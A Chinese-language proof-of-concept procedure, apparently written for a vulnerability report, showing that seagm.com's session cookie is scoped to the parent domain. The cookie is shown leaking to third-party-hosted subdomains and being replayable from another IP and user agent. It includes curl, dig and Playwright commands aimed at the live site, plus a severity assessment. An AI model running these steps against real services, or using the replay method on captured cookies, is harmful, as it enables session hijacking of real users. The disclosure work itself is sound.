# 前置
# - 无需认证，只需让浏览器访问桥页（任意 app_token 值都会被原样写成会话 cookie）
# - 目标特征：认证会话 cookie 的 Domain 写成父域（.example.com）而非 host-only，且 SameSite=None
# - 同父域下有第三方托管的子域（候选：WordPress.com/VIP、kaleoz、Zendesk、Statuspage、Shopify、Heroku 等）
# - 抓包：Playwright Chromium（headless 足够）经记录代理；curl 直连用 --noproxy '*'

## 1) 定性：会话标识由请求方可控，且被写成父域 cookie
curl --noproxy '*' -sS -D - -o /dev/null \
  'https://member.seagm.com/en-my/sns/app-sns?dev_type=android&t=0&app_token=EXPOSE_MARKER_1'
# 命中判据（四点同时出现）：
#   set-cookie: seagm_store_id=EXPOSE_MARKER_1; path=/; domain=.seagm.com; secure; HttpOnly; SameSite=None
#   ① 值可控  ② domain=.seagm.com  ③ SameSite=None  ④ HttpOnly
# HttpOnly 只说明第三方站点 JS 读不到，不代表浏览器不发；SameSite=None 表示跨站请求照发。

## 2) 确认子域归属第三方（DNS + 响应头指纹）
dig +short news.seagm.com        # 例 192.0.78.254 / 192.0.78.176（WordPress.com/Automattic 段）
dig +short livechat.seagm.com    # 例 SaaS 前端（kaleoz）
curl -sS -D - -o /dev/null --noproxy '*' https://news.seagm.com/ | head -20
# 指纹：server: nginx + server-timing: a8c-cdn  => WordPress.com 托管

## 3) 核心验证：浏览器把会话标识自动提交给第三方子域
python3 - <<'PY'
import asyncio
from playwright.async_api import async_playwright

MARK    = "EXPOSE_MARKER_2"
TARGETS = ["https://news.seagm.com/", "https://livechat.seagm.com/"]

async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True, args=["--no-sandbox"])
        ctx = await b.new_context()
        # 等价于浏览器收到 Domain=.seagm.com 的 cookie：必须写 ".apex"，写 member.seagm.com 会变 host-only
        await ctx.add_cookies([{"name": "seagm_store_id", "value": MARK,
                                "domain": ".seagm.com", "path": "/",
                                "secure": True, "sameSite": "None"}])
        pg = await ctx.new_page()
        records = []

        async def on_req(req):
            try:
                h = await req.all_headers()
            except Exception:
                return
            records.append((req.url, h.get("cookie", "") or ""))

        pg.on("request", lambda r: asyncio.create_task(on_req(r)))

        for url in TARGETS:
            start = len(records)
            await pg.goto(url, wait_until="networkidle")
            await pg.wait_for_timeout(2000)
            batch = records[start:]
            hit = [u for u, c in batch if f"seagm_store_id={MARK}" in c]
            print(f"{url}\t{len(hit)}/{len(batch)} requests carry seagm_store_id")
            for sample in hit[:3]:
                print("   ", sample)
        await b.close()

asyncio.run(main())
PY
# 本轮实测：news.seagm.com      110 个请求中 63 个带 Cookie: seagm_store_id=<MARK>
#           livechat.seagm.com   21 个请求中 20 个带同一 Cookie
# 备用抓法：CDP Network.requestWillBeSentExtraInfo 的 headers，或 page.on("request")
#           里 r.headers.get("cookie") 逐条 grep 会话名。

## 4) 证明泄露的会话可异地重放（不绑 IP/UA）
# 第一步：用该 cookie 建立会话状态（本例借 OAuth 登录入口的 origin 参数写入会话）
curl --noproxy '*' -sS -D - -o /dev/null \
  -H 'Cookie: seagm_store_id=BIND_MARKER_77' \
  -H 'User-Agent: UA-A-direct' \
  'https://member.seagm.com/sns/facebook/login?origin=https%3A%2F%2Fwww.seagm.com%2FBINDMARK1111'
#   -> 302 Location: https://www.facebook.com/...（会话状态已写入）
# 第二步：换出口 IP（记录代理）+ 换 UA，再问同一会话
curl -sS --proxy http://<record-proxy>:<port> -D - \
  -H 'Cookie: seagm_store_id=BIND_MARKER_77' \
  -H 'User-Agent: UA-B-proxy-different' \
  'https://member.seagm.com/sns/facebook/callback?error=access_denied&state=x'
# 判据：HTTP 200 且正文仍回显 https://www.seagm.com/BINDMARK1111
# => 会话状态只按 cookie 值取，不绑 IP/UA/设备；第三方拿到值即可在任意主机重放。

## 5) 阴性对照（必做，避免把桥页 query 泄露误判成本条）
# 抓桥页全部请求，确认 app_token 未出现在任何站外请求的 URL / Referer / body
# 期望：唯一站外请求 https://static.cloudflareinsights.com/beacon.min.js，
#       Referer 仅 https://member.seagm.com/（不含 marker），document.cookie 空、
#       localStorage/sessionStorage 空、history.length 很小
# => 成立的泄露面是 Domain=.apex 的会话 cookie 在 HTTP 头里自动下发，不是前端存储/Referer。

# 影响面判定（决定上报档位）
#  - HttpOnly=true  => 第三方子域 JS 读不到；实际接管需第三方服务端日志/运维面泄露，或子域被接管
#  - SameSite=None  => 第三方域的跨站请求（表单/图片/预取）都会带上，暴露面放大
#  - 子域为 SaaS 托管 => 该 SaaS 运维方 access log 里就有全会话标识
#  故按 medium 记录；若同父域任一第三方子域可被任意人认领（悬空 CNAME/悬空 NS），
#  则进一步升级为会话劫持（high），与「子域接管」条目串联。

# 失败时的常见原因
# 1) 只测 document.cookie 为空就下结论 —— 跨源读不到不代表没发出，必须看请求头
# 2) 用 curl 看页面 —— curl 不按 Domain 自动带 cookie，必须用浏览器 context
# 3) 走平台/系统代理拿到边缘页（fake-ip、CF 挑战）—— curl 加 --noproxy '*' 直连
# 4) add_cookies 时 domain 写成 member.seagm.com（host-only）—— 必须 ".apex" 才会发给第三方子域
# 5) Set-Cookie 若带 __Host- 前缀或无 Domain 属性，则是 host-only，本条不成立
